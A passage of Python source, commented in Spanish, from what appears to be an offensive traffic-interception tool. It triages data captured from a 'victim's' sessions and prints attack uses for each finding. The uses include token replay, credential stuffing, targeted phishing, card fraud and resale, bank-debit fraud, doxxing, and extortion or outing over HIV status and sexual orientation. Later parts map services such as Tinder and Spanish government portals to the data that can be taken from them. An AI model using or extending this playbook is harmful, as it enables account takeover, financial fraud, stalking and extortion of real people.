        return any(k in dl for k in CDN_KEYWORDS) or main_root != dom_root

    # ── 1. TRAFICO ────────────────────────────────────────────────
    w("1. TRAFICO — Datos extraidos del contenido de red")
    w("-" * 50)

    ANALYTICS_PREFIXES = ("_ga", "_gid", "_fb", "_beamer", "cookie_consent",
                          "gdpr", "currentlang", "consent")
    SESSION_PATTERNS   = ("session", "auth", "token", "jwt", "sid",
                          "phpsessid", "jsessionid", "bb_", "asp.net")

    # ── Filtrar FPs y datos propios ──
    # Solo interesan datos que el SERVICIO OBJETIVO expone sobre OTROS usuarios
    # Los datos ownership=="own" son del propio operador/sesión — no son hallazgos de ataque
    fp_descartados   = [f for f in findings if f.get("fp_suspect")]
    findings_reales  = [f for f in findings if not f.get("fp_suspect")]
    findings_exposed = [f for f in findings_reales if f.get("ownership") != "own"]
    own_excluidos    = len(findings_reales) - len(findings_exposed)

    # ── Pre-procesar GPS: lat+lon separados → pares de coordenadas ──
    _GPS_TYPE = "Ubicación precisa (GPS) a terceros"
    _gps_raw  = [f for f in findings_exposed if f.get("type") == _GPS_TYPE]
    _resto    = [f for f in findings_exposed if f.get("type") != _GPS_TYPE]

    if _gps_raw:
        from collections import defaultdict as _dd
        _by_url = _dd(lambda: {"lats": [], "lons": []})
        for _gf in _gps_raw:
            _v = _gf.get("value", "")
            _u = _gf.get("url", "")
            _num = _v.split(":", 1)[-1].strip() if ":" in _v else _v
            if '"lat"' in _v.lower():
                _by_url[_u]["lats"].append((_num, _gf))
            else:
                _by_url[_u]["lons"].append((_num, _gf))
        _seen_pairs = set()
        _gps_paired = []
        for _u, _coords in _by_url.items():
            _lats, _lons = _coords["lats"], _coords["lons"]
            for _i in range(min(len(_lats), len(_lons))):
                _pair = f"{_lats[_i][0]}, {_lons[_i][0]}"
                if _pair not in _seen_pairs:
                    _seen_pairs.add(_pair)
                    _gps_paired.append({
                        "type": _GPS_TYPE,
                        "value": _pair,
                        "url": _u,
                        "score": 8,
                        "severity": "high",
                        "source": _lats[_i][1].get("source", "RESP body"),
                        "ownership": "exposed",
                    })
        findings_exposed = _gps_paired + _resto

    if not findings_exposed:
        w("  Sin hallazgos de trafico sobre otros usuarios en esta sesion.")
        if own_excluidos:
            w(f"  ({own_excluidos} hallazgo(s) de sesion propia excluido(s) — datos del operador, no de la victima)")
        if fp_descartados:
            w(f"  ({len(fp_descartados)} hallazgo(s) descartado(s) como falso positivo — ver findings.json campo fp_reason)")
        w("  Consejo: captura mas larga o navega paginas con login activo.")
    else:
        for f in sorted(findings_exposed, key=lambda x: -x.get("score", 0)):
            typ   = f.get("type", "?")
            val   = f.get("value", "")
            url   = f.get("url", "")
            score = f.get("score", 0)
            try:
                domain = urlparse(url).netloc
            except Exception:
                domain = "?"

            # ── Juicio de valor por tipo de hallazgo ──
            if "email" in typ.lower():
                email_domain = val.split("@")[-1].lower() if "@" in val else ""
                vendor = next((v for k, v in KNOWN_VENDORS.items() if k in email_domain), None)
                if vendor:
                    valor = "BAJO"
                    juicio = f"Email de {vendor}. No es del objetivo."
                    usos = [
                        "Confirmar que el objetivo usa esta plataforma/proveedor (OSINT de stack tecnologico).",
                        "Nada mas — no accionable para atacar al objetivo directamente.",
                    ]
                else:
                    valor = "MEDIO-ALTO"
                    juicio = "Email real del objetivo embebido en JS o respuesta del servidor."
                    usos = [
                        "Phishing dirigido: email real del soporte/admin, mas creible que uno inventado.",
                        "Reconocimiento interno: formato del email revela convencion de nombres (nombre.apellido@, inicial...) — escalar a otros empleados.",
                        "Verificacion de existencia en HIBP, hunter.io, LinkedIn.",
                        "Objetivo de ingenieria social: contacto directo haciendose pasar por usuario o partner.",
                    ]

            elif "bearer" in typ.lower() or "jwt" in typ.lower():
                valor = "ALTO"
                juicio = "Token de autenticacion en trafico."
                usos = [
                    "Acceso directo a la API del servicio sin usuario/contrasena si el token no ha expirado.",
                    "Decodificar el JWT (base64 del payload) para extraer: userId, roles, permisos, expiracion.",
                    "Replay attack: reusar el token desde otra IP/dispositivo (si no hay device binding).",
                    "Enumerar endpoints de la API autenticada con el token.",
                ]

            elif "api key" in typ.lower() or "api_key" in typ.lower() or ("key" in typ.lower() and "api" in typ.lower()):
                valor = "ALTO"
                juicio = "API key expuesta en trafico."
                usos = [
                    "Probar permisos: lectura vs escritura vs admin.",
                    "Acceder a datos de otros usuarios si la API no filtra por ownership.",
                    "Hacer peticiones en nombre del objetivo (spam, abuso de servicio, exfiltracion).",
                    "Si es de tercero (Maps, Stripe, Twilio): abusar de cuota o extraer datos de clientes.",
                ]

            elif "aws" in typ.lower():
                valor = "CRITICO"
                juicio = "Credencial AWS expuesta. Acceso potencial a infraestructura completa."
                usos = [
                    "Enumerar servicios activos (S3, EC2, RDS, Lambda...).",
                    "Exfiltrar datos de S3 buckets y bases de datos.",
                    "Crear recursos para mineria de criptomonedas (coste para el objetivo).",
                    "Escalar privilegios si la clave tiene permisos IAM.",
                ]

            elif "stripe" in typ.lower():
                valor = "CRITICO"
                juicio = "Clave Stripe expuesta en trafico."
                usos = [
                    "sk_live: crear cargos contra tarjetas de clientes, ver datos financieros, hacer reembolsos.",
                    "Enumeracion de clientes y transacciones.",
                    "pk_live: identificar la cuenta para ataques dirigidos.",
                ]

            elif "password" in typ.lower() or "contraseña" in typ.lower():
                valor = "CRITICO"
                juicio = "Credencial en texto claro en trafico."
                usos = [
                    "Login directo al servicio.",
                    "Credential stuffing: probar en otros servicios (reutilizacion de contrasena es comun).",
                    "Pivot: contrasena de sistema puede ser la misma de email corporativo, VPN, etc.",
                ]

            elif "oauth" in typ.lower() or "refresh token" in typ.lower():
                valor = "CRITICO"
                juicio = "OAuth refresh token expuesto. Permite renovar access tokens indefinidamente."
                usos = [
                    "Generar nuevos access tokens sin necesitar las credenciales del usuario.",
                    "Acceso permanente hasta que el usuario revoque manualmente el token.",
                    "Bypass de 2FA: el refresh token ya paso la autenticacion fuerte.",
                ]

            elif "iban" in typ.lower():
                valor = "CRITICO"
                juicio = "Cuenta bancaria expuesta en trafico."
                usos = [
                    "Domiciliaciones fraudulentas (debito directo) si se tiene el nombre del titular.",
                    "Ingenieria social bancaria: llamar haciendose pasar por el banco con el IBAN real.",
                    "Combinado con DNI/nombre: suplantacion en tramites financieros.",
                ]

            elif "private key" in typ.lower() or "clave privada" in typ.lower():
                valor = "CRITICO"
                juicio = "Clave privada expuesta en trafico. La mas grave posible."
                usos = [
                    "Descifrar todo el trafico TLS del servidor (si es la clave del certificado).",
                    "Firmar peticiones como el servidor (suplantacion completa).",
                    "Si es clave SSH: acceso remoto directo al servidor.",
                ]

            elif "gps" in typ.lower() or "ubicaci" in typ.lower() or "location" in typ.lower():
                valor = "ALTO"
                juicio = "Coordenadas GPS precisas expuestas en trafico."
                usos = [
                    "Geolocalizacion en tiempo real: saber donde esta el objetivo fisicamente.",
                    "Si van a terceros (adtech, analytics): tracking de movimientos sin consentimiento (violacion GDPR).",
                    "En apps de citas: triangulacion para identificar ubicacion exacta del usuario.",
                    "Cruzar con otros datos (nombre, foto, horarios) para doxxing fisico.",
                ]

            elif "vih" in typ.lower() or "serolog" in typ.lower() or "hiv" in typ.lower():
                valor = "CRITICO"
                juicio = "Dato de salud sensible (VIH) expuesto. Violacion directa de GDPR Art.9."
                usos = [
                    "Extorsion: amenazar con revelar el estado serologico publicamente.",
                    "Discriminacion: el dato puede usarse para atacar o excluir al objetivo.",
                    "En manos de terceros (adtech): perfil de salud vendible sin consentimiento.",
                    "Multas regulatorias: categoria especial GDPR Art.9 — requiere consentimiento explicito.",
                ]

            elif "orientaci" in typ.lower() or "sexual" in typ.lower() or "etnia" in typ.lower() or "ethnicity" in typ.lower() or "gender" in typ.lower():
                valor = "CRITICO"
                juicio = "Dato personal de categoria especial (GDPR Art.9) expuesto en trafico."
                usos = [
                    "Extorsion o revelacion no consentida ('outing').",
                    "En paises donde la orientacion sexual es ilegal: riesgo fisico para el objetivo.",
                    "Perfil de discriminacion: empleadores, seguros, etc.",
                    "Multas regulatorias: categoria especial GDPR, requiere consentimiento explicito.",
                ]

            elif "adtech" in typ.lower() or "tracker" in typ.lower():
                valor = "MEDIO"
                juicio = "Plataforma de adtech/tracking detectada en trafico."
                usos = [
                    "Confirmar que el sitio envia datos de comportamiento a terceros.",
                    "Verificar que datos acompañan las llamadas al SDK — puede estar filtrando PII sensible.",
                    "Si se envian GPS, VIH u orientacion a estas plataformas: violacion GDPR/CCPA con multas.",
                    "Argumento para reguladores: evidencia de envio de datos sin consentimiento valido.",
                ]

            elif "bitcoin" in typ.lower() or "btc" in typ.lower():
                valor = "MEDIO"
                juicio = "Direccion Bitcoin detectada en trafico."
                usos = [
                    "Enlazar identidad del objetivo con actividad financiera en blockchain (trazable publicamente).",
                    "OSINT: buscar transacciones asociadas — historial de pagos, saldos, contrapartes.",
                    "En extorsion: direccion para exigir rescate.",
                ]

            elif "ethereum" in typ.lower() or "eth wallet" in typ.lower():
                valor = "MEDIO"
                juicio = "Direccion Ethereum detectada en trafico."
                usos = [
                    "Vincular identidad con actividad DeFi/NFT en blockchain publica.",
                    "OSINT: historial de transacciones, contratos interactuados, saldo.",
                ]

            elif "dni" in typ.lower() or "nie" in typ.lower():
                valor = "ALTO"
                juicio = "Documento de identidad espanol expuesto en trafico."
                usos = [
                    "Suplantacion de identidad en tramites administrativos y bancarios.",
                    "Combinado con nombre y fecha de nacimiento: acceso a servicios de la administracion.",
                    "Solicitud de creditos fraudulentos.",
                ]

            elif "sendgrid" in typ.lower():
                valor = "ALTO"
                juicio = "Clave SendGrid expuesta. Permite enviar emails como cualquier dominio verificado."
                usos = [
                    "Phishing de alta confianza: emails del dominio del objetivo, sin filtros SPF/DKIM.",
                    "Spam masivo a cargo del objetivo (reputacion y coste).",
                ]

            elif "twilio" in typ.lower():
                valor = "ALTO"
                juicio = "Credencial Twilio expuesta. Acceso a SMS y llamadas."
                usos = [
                    "Enviar SMS fraudulentos desde el numero del objetivo.",
                    "Interceptar OTPs si el objetivo usa Twilio para 2FA.",
                    "Coste economico: cargos de SMS/llamadas al objetivo.",
                ]

            elif "gcp" in typ.lower() or "google cloud" in typ.lower():
                valor = "ALTO"
                juicio = "API key de Google Cloud expuesta."
                usos = [
                    "Consumir cuota de APIs de pago (Maps, Translate, Vision...) a coste del objetivo.",
                    "Segun permisos: acceso a datos de GCS, BigQuery, Pub/Sub.",
                ]

            elif "access_token" in typ.lower() or ("cookie" in typ.lower() and "sesión" in typ.lower()):
                valor = "ALTO"
                juicio = "Token de sesion/acceso capturado en URL o trafico."
                usos = [
                    "Si es OAuth2 access_token: llamar a la API REST del servicio autenticado como el usuario.",
                    "Los tokens en URL se filtran en logs de servidor y en el header Referer — mayor exposicion.",
                    "Probar el token directamente contra el endpoint de la API antes de que expire.",
                ]

            elif "tarjeta" in typ.lower() or "credit" in typ.lower() or "pan" in typ.lower():
                valor = "CRITICO"
                juicio = "Numero de tarjeta de credito/debito en trafico. Violacion directa de PCI-DSS."
                usos = [
                    "Fraude directo: cargo contra la tarjeta si se dispone del CVV y fecha de caducidad.",
                    "Carding: probar el PAN en comercios con verificacion minima.",
                    "Venta del PAN en mercados de carding.",
                    "El comercio/plataforma puede recibir multas PCI-DSS por exposicion.",
                ]

            elif "ip" in typ.lower() or "dirección ip" in typ.lower():
                valor = "BAJO"
                juicio = "Direccion IP en trafico."
                usos = [
                    "Geolocalizacion aproximada (ciudad/pais) del usuario o del servidor.",
                    "Si es IP de servidor: punto de partida para reconocimiento de infraestructura.",
                    "Cruzar con bases de datos de VPN/Tor para anonimato del objetivo.",
                ]

            elif "stalkerware" in typ.lower():
                valor = "CRITICO"
                juicio = "Trafico hacia app de vigilancia comercial detectado."
                usos = [
                    "El objetivo tiene instalada una app de vigilancia (mSpy, FlexiSPY, etc.).",
                    "Alguien monitoriza ubicacion, mensajes y llamadas del objetivo sin consentimiento.",
                    "Evidencia para denuncia legal (stalking/acoso).",
                ]

            else:
                valor = "BAJO"
                juicio = f"Dato de tipo '{typ}' capturado en trafico."
                usos = ["Revisar el valor en contexto para determinar si tiene valor de ataque especifico."]

            w("")
            w(f"  [{valor}] {typ}: {val[:70]}")
            w(f"  Fuente: {domain}  |  Puntuacion: {score}/10")
            w(f"  Juicio: {juicio}")
            w(f"  Para que sirve:")
            for uso in usos:
                w(f"    - {uso}")

        if own_excluidos:
            w("")
            w(f"  [Datos propios excluidos: {own_excluidos} — sesion del operador, no de la victima]")
        if fp_descartados:
            w("")
            w(f"  [FP descartados: {len(fp_descartados)}]")
            for _fp in fp_descartados:
                w(f"    {_fp.get('type','?')}: {str(_fp.get('value',''))[:60]} — {_fp.get('fp_reason','')[:80]}")

    w("")
    w("")

    # ── 2. CABECERAS ──────────────────────────────────────────────
    w("2. CABECERAS DE SEGURIDAD — Misconfiguraciones HTTP")
    w("-" * 50)
    w("")

    by_domain = defaultdict(list)
    for s in security_findings:
        try:
            d = urlparse(s.get("url", "")).netloc
        except Exception:
            d = "?"
        by_domain[d].append(s)

    target_doms = [d for d in by_domain if not is_third_party(d)]
    third_doms  = [d for d in by_domain if is_third_party(d)]

    # ── Recolectar contexto de cookies por dominio para cruzar con cabeceras ──
    cookies = [sf for sf in storage_findings if sf.get("type") == "cookie"]
    def get_cookie_context_for_domain(domain):
        """Devuelve contexto de cookies para un dominio: hay session sin HttpOnly? hay Secure? etc."""
        domain_cookies = []
        for c in cookies:
            cdom = c.get("domain", "").lstrip(".")
            if domain and cdom and (domain in cdom or cdom in domain or
                ".".join(domain.split(".")[-2:]) == ".".join(cdom.split(".")[-2:])):
                domain_cookies.append(c)
        has_session_no_httponly = any(c.get("cookie_criticality") == "CRITICO" for c in domain_cookies)
        has_session_with_httponly = any(c.get("severity") == "own_session" and c.get("httpOnly", False) for c in domain_cookies)
        has_secure = any(c.get("secure", False) for c in domain_cookies)
        all_secure = all(c.get("secure", False) for c in domain_cookies) if domain_cookies else False
        session_cookies = [c for c in domain_cookies if c.get("severity") == "own_session"]
        session_no_httponly = [c for c in session_cookies if not c.get("httpOnly", False)]
        session_with_httponly = [c for c in session_cookies if c.get("httpOnly", False)]
        return {
            "has_session_no_httponly": has_session_no_httponly,
            "has_session_with_httponly": has_session_with_httponly,
            "all_secure": all_secure,
            "session_no_httponly": session_no_httponly,
            "session_with_httponly": session_with_httponly,
            "total_cookies": len(domain_cookies),
        }

    def get_header_info_with_context(label, cookie_ctx):
        """Igual que get_header_info pero ajusta severidad y explicacion segun las cookies."""
        label_l = label.lower()

        # ── CSP ──
        if "csp" in label_l:
            if cookie_ctx["has_session_no_httponly"]:
                return (
                    "CRITICO",
                    "Sin CSP Y cookies de sesion SIN HttpOnly — XSS roba sesiones directamente.",
                    [
                        "document.cookie expone las cookies de sesion — un XSS las envia al atacante.",
                        "Sin CSP no hay restriccion de scripts: el atacante carga payloads de cualquier dominio.",
                        "Acceso total a la cuenta: el atacante entra con la cookie robada, sin 2FA ni contraseña.",
                    ]
                )
            elif cookie_ctx["has_session_with_httponly"]:
                return (
                    "MEDIO",
                    "Sin CSP, pero las cookies de sesion tienen HttpOnly — XSS no puede robarlas con document.cookie.",
                    [
                        "XSS no roba cookies de sesion (HttpOnly lo impide), pero puede: keylogging, robo de localStorage, redirigir al usuario.",
                        "Sin CSP no hay restriccion de scripts: el atacante carga payloads de cualquier dominio.",
                        "Riesgo reducido respecto a 'sin HttpOnly', pero no eliminado. CSP es defensa en profundidad.",
                    ]
                )
            else:
                return (
                    "BAJO-MEDIO",
                    "Sin CSP. No se detectaron cookies de sesion en este dominio — el riesgo principal es XSS con keylogging o redireccion.",
                    [
                        "Sin CSP no hay restriccion de scripts, pero sin cookies de sesion el impacto es limitado.",
                        "El atacante puede hacer keylogging o redirigir, pero no robar sesiones directamente.",
                    ]
                )

        # ── HSTS ──
        if "hsts" in label_l:
            if cookie_ctx["all_secure"]:
                return (
                    "BAJO",
                    "Sin HSTS, pero todas las cookies tienen flag Secure — no se envian por HTTP.",
                    [
                        "SSL stripping puede degradar la conexion, pero las cookies Secure no viajan en claro.",
                        "Riesgo: inyeccion de contenido (scripts, imagenes) en la respuesta HTTP degradada.",
                        "HSTS es defensa en profundidad — recomendado pero no critico con Secure flag.",
                    ]
                )
            elif cookie_ctx["has_session_no_httponly"] or cookie_ctx["has_session_with_httponly"]:
                return (
                    "MEDIO",
                    "Sin HSTS y hay cookies de sesion sin flag Secure — vulnerables a SSL stripping.",
                    [
                        "Un atacante en WiFi publica puede degradar HTTPS a HTTP y capturar cookies sin Secure.",
                        "HSTS fuerza HTTPS en todas las conexiones, eliminando el vector de degradacion.",
                    ]
                )
            else:
                return (
                    "BAJO",
                    "Sin HSTS — sin cookies de sesion detectadas, el riesgo es degradar la conexion.",
                    [
                        "SSL stripping puede inyectar contenido en la respuesta HTTP.",
                        "Sin cookies de sesion, el impacto es limitado.",
                    ]
                )

        # ── X-Frame-Options ──
        if "x-frame" in label_l or "frame" in label_l:
            if cookie_ctx["has_session_with_httponly"] or cookie_ctx["has_session_no_httponly"]:
                return (
                    "MEDIO",
                    "Sin X-Frame-Options — clickjacking posible contra la sesion del usuario.",
                    [
                        "Superponer iframe invisible sobre pagina legitima y capturar clicks del usuario.",
                        "El usuario cree que hace clic en la pagina real, pero hace clic en el iframe del atacante.",
                        "Las cookies de sesion (incluso con HttpOnly) se envian automaticamente en el iframe.",
                    ]
                )
            else:
                return (
                    "BAJO",
                    "Sin X-Frame-Options — sin cookies de sesion, el riesgo de clickjacking es limitado.",
                    [
                        "Clickjacking: superponer iframe sobre pagina legitima.",
                        "Sin sesion activa, el atacante no puede realizar acciones autenticadas.",
                    ]
                )

        # ── Referrer-Policy ──
        if "referrer" in label_l:
            return (
                "BAJO-MEDIO",
                "Sin Referrer-Policy la URL completa se envia al dominio de destino al navegar.",
                [
                    "Si hay tokens en la URL (ej. ?token=xxx), el sitio de destino los recibe en el header Referer.",
                    "Filtracion de rutas internas o parametros de sesion a terceros (analytics, CDN).",
                ]
            )

        # ── Permissions-Policy ──
        if "permissions" in label_l:
            return (
                "BAJO-MEDIO",
                "Sin Permissions-Policy un XSS puede activar camara/microfono/geoloc sin permiso adicional.",
                [
                    "Combinado con XSS: activar camara/microfono silenciosamente.",
                    "Acceder a geoloc del usuario desde el contexto de la pagina comprometida.",
                ]
            )

        # ── X-Content-Type ──
        if "x-content" in label_l:
            return (
                "BAJO",
                "Sin X-Content-Type el navegador puede interpretar respuestas como HTML/JS aunque no lo sean.",
                [
                    "MIME sniffing attack: subir archivo con contenido JS disfrazado de imagen — el navegador lo ejecuta.",
                ]
            )

        # ── X-XSS-Protection ──
        if "x-xss" in label_l:
            return (
                "MUY BAJO",
                "Header legacy. Los navegadores modernos lo ignoran. Solo relevante en IE/Edge antiguo.",
                [
                    "Practicamente irrelevante en 2025. No actuar sobre esto.",
                ]
            )

        # ── CORS ──
        if "cors" in label_l:
            return (
                "CRITICO",
                "CORS mal configurado permite que cualquier sitio web externo haga peticiones autenticadas a la API del objetivo.",
                [
                    "Desde una pagina maliciosa: fetch() a la API del objetivo con las cookies de la victima — sin XSS.",
                    "Exfiltrar datos privados (mensajes, historial, perfil) si la API los expone.",
                    "Bypass completo de CORS: el atacante lee la respuesta directamente.",
                ]
            )

        # ── null origin ──
        if "null" in label_l:
            return (
                "ALTO",
                "Origin 'null' permitido. Un iframe sandboxed tiene origin null — bypass trivial.",
                [
                    "Generar iframe sandboxed en pagina maliciosa → origin null → acceso a API del objetivo.",
                    "No requiere XSS ni nada especial — solo un iframe con sandbox attribute.",
                ]
            )

        # ── Fallback ──
        return ("BAJO", "Misconfiguracion de cabecera.", ["Revisar documentacion del header."])

    if target_doms:
        w(f"  DOMINIO OBJETIVO — {main_domain or 'detectado'}")
        w("  Estos fallos SI afectan al objetivo directamente:")
        w("")
        for d in target_doms:
            cookie_ctx = get_cookie_context_for_domain(d)
            for s in by_domain[d]:
                valor, juicio, usos = get_header_info_with_context(s["label"], cookie_ctx)
                icon = "X" if s["type"] == "missing_header" else "!"
                w(f"  [{valor}] {icon} {s['label']}")
                w(f"  Juicio: {juicio}")
                w(f"  Para que sirve:")
                for uso in usos:
                    w(f"    - {uso}")
                # Añadir contexto de cookies si es relevante
                if cookie_ctx["total_cookies"] > 0:
                    if cookie_ctx["session_no_httponly"]:
                        w(f"  ⚠ Cookies de sesion SIN HttpOnly: {len(cookie_ctx['session_no_httponly'])} — XSS las roba directamente")
                    if cookie_ctx["session_with_httponly"]:
                        w(f"  ✓ Cookies de sesion CON HttpOnly: {len(cookie_ctx['session_with_httponly'])} — protegidas contra XSS")
                w("")
    else:
        w("  No se detectaron fallos de cabecera en el dominio objetivo directo.")
        w("")

    if third_doms:
        w(f"  TERCEROS / CDN ({len(third_doms)} dominios) — NO son del objetivo:")
        for d in third_doms:
            cnt = len(by_domain[d])
            w(f"    {d}  ({cnt} fallos) — IGNORAR")
        w("  Razon: Son infraestructura de vendors (CDN, analytics, telemetria).")
        w("         El objetivo no controla esos servidores. No son vectores de ataque contra el.")

    w("")
    w("")

    # ── 3. COOKIES ────────────────────────────────────────────────
    w("3. COOKIES — Storage del navegador")
    w("-" * 50)
    w("")

    cookies = [sf for sf in storage_findings if sf.get("type") == "cookie"]

    # Separar cookies del objetivo vs terceros
    target_cookies = []
    third_party_cookies = []

    for c in cookies:
        domain = c.get("domain", "").lstrip(".")
        is_target = False
        if main_domain:
            main_root = ".".join(main_domain.split(".")[-2:])
            if main_root in domain:
                is_target = True
        if is_target:
            target_cookies.append(c)
        else:
            third_party_cookies.append(c)

    # ── Cookies del OBJETIVO ──
    # Triae por criticidad real, no solo por nombre
    CRIT_ORDER = {"CRITICO": 0, "ALTO": 1, "MEDIO": 2, "BAJO": 3, "INFO": 4}
    target_by_crit = {}
    for c in target_cookies:
        crit = c.get("cookie_criticality", "BAJO")
        if crit not in target_by_crit:
            target_by_crit[crit] = []
        target_by_crit[crit].append(c)

    if target_cookies:
        w(f"  COOKIES DEL OBJETIVO ({main_domain}) — {len(target_cookies)} cookies")
        w("  Estas SI pertenecen al sitio que estas auditando:")
        w("")

        # Mostrar por orden de criticidad
        for crit_level in ["CRITICO", "ALTO", "MEDIO", "BAJO", "INFO"]:
            group = target_by_crit.get(crit_level, [])
            if not group:
                continue

            crit_icon = {"CRITICO": "!!", "ALTO": "!", "MEDIO": "~", "BAJO": "-", "INFO": "o"}[crit_level]

            if crit_level == "CRITICO":
                w(f"  [{crit_level}] {crit_icon} Cookies de sesion SIN HttpOnly ({len(group)}):")
                w("  Estos son robables por XSS — document.cookie las expone directamente.")
                w("")
            elif crit_level == "ALTO":
                w(f"  [{crit_level}] {crit_icon} Cookies de sesion CON HttpOnly ({len(group)}):")
                w("  Protegidas contra XSS. Solo accesibles con acceso al dispositivo (malware/extensión).")
                w("")
            elif crit_level == "MEDIO":
                w(f"  [{crit_level}] {crit_icon} Tokens CSRF sin HttpOnly ({len(group)}):")
                w("  XSS puede robarlos para ataques CSRF, pero no dan acceso a la sesion.")
                w("")
            elif crit_level == "BAJO":
                w(f"  [{crit_level}] {crit_icon} Cookies de bajo riesgo ({len(group)}):")
                w("  Preferencias, configuracion, o cookies de sesion CON HttpOnly (protegidas contra XSS).")
                w("")
            elif crit_level == "INFO":
                w(f"  [{crit_level}] {crit_icon} Cookies sin impacto ({len(group)}):")
                w("  Analytics, tracking, o cookies con HttpOnly que no son de sesion.")
                w("  No requieren accion.")
                w("")

            for c in group:
                w(f"    {c['label']}")
                flags = c.get("flags", [])
                for fl in flags:
                    w(f"      {fl}")
                w(f"    Triaje: {c.get('cookie_triage', 'Sin clasificar')}")
                w("")
    else:
        w(f"  No se detectaron cookies del objetivo ({main_domain or '?'}).")
        w("")

    # ── Cookies de TERCEROS ──
    if third_party_cookies:
        # Agrupar por dominio raíz
        third_domains = {}
        for c in third_party_cookies:
            domain = c.get("domain", "").lstrip(".")
            root = ".".join(domain.split(".")[-2:]) if domain else "?"
            if root not in third_domains:
                third_domains[root] = []
            third_domains[root].append(c)

        w(f"  COOKIES DE TERCEROS — {len(third_party_cookies)} cookies de {len(third_domains)} dominios")
        w("  Estas NO son del objetivo. Son de Google, Instagram, etc.")
        w("  Solo interesantes si quieres secuestrar sesiones de esos servicios.")
        w("")

        # Triae por criticidad (igual que las del objetivo)
        tp_by_crit = {}
        for c in third_party_cookies:
            crit = c.get("cookie_criticality", "BAJO")
            if crit not in tp_by_crit:
                tp_by_crit[crit] = []
            tp_by_crit[crit].append(c)

        for crit_level in ["CRITICO", "ALTO", "MEDIO", "BAJO", "INFO"]:
            group = tp_by_crit.get(crit_level, [])
            if not group:
                continue
            if crit_level == "CRITICO":
                w(f"  [{crit_level}] Cookies de sesion de terceros SIN HttpOnly ({len(group)}):")
                w("  Robables por XSS en el dominio de terceros. Da acceso a esa cuenta.")
            elif crit_level == "ALTO":
                w(f"  [{crit_level}] Cookies de sesion de terceros CON HttpOnly ({len(group)}):")
                w("  Protegidas contra XSS. Solo accesibles con acceso al dispositivo.")
            elif crit_level == "INFO":
                w(f"  [{crit_level}] Cookies de terceros sin impacto ({len(group)}):")
                w("  Analytics, tracking. No accionables.")
            else:
                w(f"  [{crit_level}] Otras cookies de terceros ({len(group)}):")
            for c in group:
                domain = c.get("domain", "")
                w(f"    {c['label']}  [{domain}]")
                w(f"      {c.get('cookie_triage', '')}")
            w("")

    if not cookies:
        w("  No se detectaron cookies.")
        w("")

    # ── RESUMEN EJECUTIVO ─────────────────────────────────────────
    w("=" * 60)
    w("RESUMEN EJECUTIVO")
    w("=" * 60)
    w("")

    high  = [f for f in findings_exposed if f.get("score", 0) >= 7]
    med   = [f for f in findings_exposed if 4 <= f.get("score", 0) < 7]
    crit_headers = [s for d in target_doms for s in by_domain[d]
                    if any(k in s["label"].lower() for k in ("csp","hsts","frame"))]
    # Recrear target_session para el resumen ejecutivo (cookies de sesion/auth del objetivo)
    target_session = [c for c in target_cookies if c.get("severity") == "own_session"]
    # Cookies criticas (sesion SIN HttpOnly) para alertar en el resumen
    target_crit_cookies = [c for c in target_cookies if c.get("cookie_criticality") == "CRITICO"]

    if not high and not target_session and not crit_headers and not target_crit_cookies:
        w("  Esta captura no genero hallazgos accionables inmediatos.")
        w("  Que hacer para mejorar resultados:")
        w("    1. Capturar mas tiempo (modo libre, navegar el objetivo 5-10 min).")
        w("    2. Navegar paginas autenticadas: panel de usuario, configuracion, pagos.")
        w("    3. Hacer acciones: enviar mensajes, subir archivos — generan mas trafico.")
        w("    4. Si el objetivo tiene login propio (no SSO): intentar autenticarse para ver cookies de sesion.")
    else:
        if high:
            w(f"  ACTUAR — {len(high)} hallazgo(s) de trafico alto valor:")
            for f in high:
                # No mostrar datos personales en el resumen ejecutivo
                _sensitive_types = {"Contraseña capturada (pre-submit)", "Contraseña en petición (propia)",
                                    "Campo de formulario (submit)", "Contraseña en formulario",
                                    "DNI/NIE español", "IBAN español"}
                _val = f['value'][:60] if f.get('type') not in _sensitive_types else "[DATO SENSIBLE — ver detalle arriba]"
                w(f"    [{f['score']}/10] {f['type']}: {_val}")
        if target_crit_cookies:
            w(f"  CRITICO — {len(target_crit_cookies)} cookie(s) de sesion SIN HttpOnly (XSS las roba directamente)")
            for c in target_crit_cookies:
                w(f"    {c['label']}")
        if target_session and not target_crit_cookies:
            w(f"  NOTA — {len(target_session)} cookie(s) de sesion detectadas, todas CON HttpOnly (protegidas contra XSS)")
        if crit_headers:
            w(f"  REVISAR — {len(crit_headers)} fallo(s) de cabecera critico(s) en dominio objetivo:")
            for s in crit_headers:
                w(f"    {s['label']} en {urlparse(s['url']).netloc}")
        if med:
            w(f"  REVISAR — {len(med)} hallazgo(s) de trafico valor medio")

    w("")

    content = "\n".join(lines)
    for path in [OUTPUT_DIR / "analysis.txt"] + ([session_dir / "analysis.txt"] if session_dir else []):
        with open(path, "w", encoding="utf-8") as out:
            out.write(content)


# ════════════════════════════════════════════════════════════════
# SUPERFICIE DE ATAQUE — Inferencia de vectores explotables
# ════════════════════════════════════════════════════════════════

# ── Mapeo de dominios → capacidades de servicio ──
_SERVICE_CAPABILITIES = {
    "blackboard.com":       "LMS — cursos, calificaciones, datos de estudiantes, evaluaciones",
    "blackboardcdn.com":   "Contenido del LMS — archivos del curso, documentos adjuntos",
    "evaluationkit.eu":    "EvaluationKit — encuestas de evaluación estudiantil",
    "elearningmedia.cloud": "Contenido multimedia del curso — snippets, colaboración",
    "microsoftonline.com":  "Microsoft 365 — email, OneDrive, Teams, SharePoint",
    "microsoft.com":        "Microsoft — email, OneDrive, Teams, SharePoint",
    "hp.com":               "HP Cloud — gestión de impresoras, configuración de red",
    "cloudflare.com":       "Cloudflare — DNS, WAF, configuración de red",
    "amazonaws.com":       "AWS — infraestructura cloud, S3, EC2, Lambda",
    "gotinder.com":        "Tinder — perfil, mensajes, ubicación, fotos",
    "instagram.com":        "Instagram — perfil, DMs, stories",
    "google.com":           "Google — email, Drive, Calendar, YouTube",
    "ally.ac":              "Ally — herramienta de accesibilidad del LMS",
    "pendo.io":             "Pendo — telemetría de producto, datos de uso",
    "smowltech.net":        "SmowlTech — proctoring, verificación de identidad",
    "planetaformacion.com": "Planeta Formación — LMS corporativo",
    "policia.gob.es":       "Policía — certificado digital, Clave DNINB",
    "seg-social.gob.es":    "Seguridad Social — Clave, prestaciones",
    "izenpe.com":           "IZENPE — certificado electrónico vasco",
}

# ── Dominios de MFA conocido ──
_MFA_DOMAINS = {
    "duosecurity.com", "okta.com", "auth0.com", "onelogin.com",
    "azuread.net", "accounts.google.com", "login.microsoftonline.com",
    "authy.com", "twilio.com", "yubico.com",
}

# ── Patrones de flujo MFA en tráfico ──
_MFA_URL_PATTERNS = [
    "/mfa/", "/mfa", "/verify", "/challenge", "/otp", "/totp",
